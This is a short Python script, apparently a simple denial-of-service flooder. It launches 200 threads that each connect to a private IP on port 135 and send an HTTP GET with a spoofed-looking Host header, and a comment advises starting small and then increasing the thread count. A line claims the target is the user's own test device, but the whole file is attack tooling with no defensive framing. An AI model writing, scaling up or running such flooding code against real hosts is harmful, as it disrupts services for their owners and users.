import threading
import socket
import time

# Target IP and Port (your own test device)
target_ip = '192.168.149.164'
target_port = 135
fake_ip = '192.168.149.167'  # Optional fake hostname (doesn’t spoof real IP)

request_count = 0

def send_request():
    global request_count
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((target_ip, target_port))

        request = f"GET / HTTP/1.1\r\nHost: {fake_ip}\r\n\r\n"
        s.sendall(request.encode('ascii'))

        s.close()
        request_count += 1
        print(f"[+] Request #{request_count} sent")
    except Exception as e:
        print(f"[!] Error: {e}")

# Launch multiple threads
num_threads = 200  # Start small, then increase
for i in range(num_threads):
    t = threading.Thread(target=send_request)
    t.start()
    time.sleep(0.01)  # Small delay to avoid socket errors
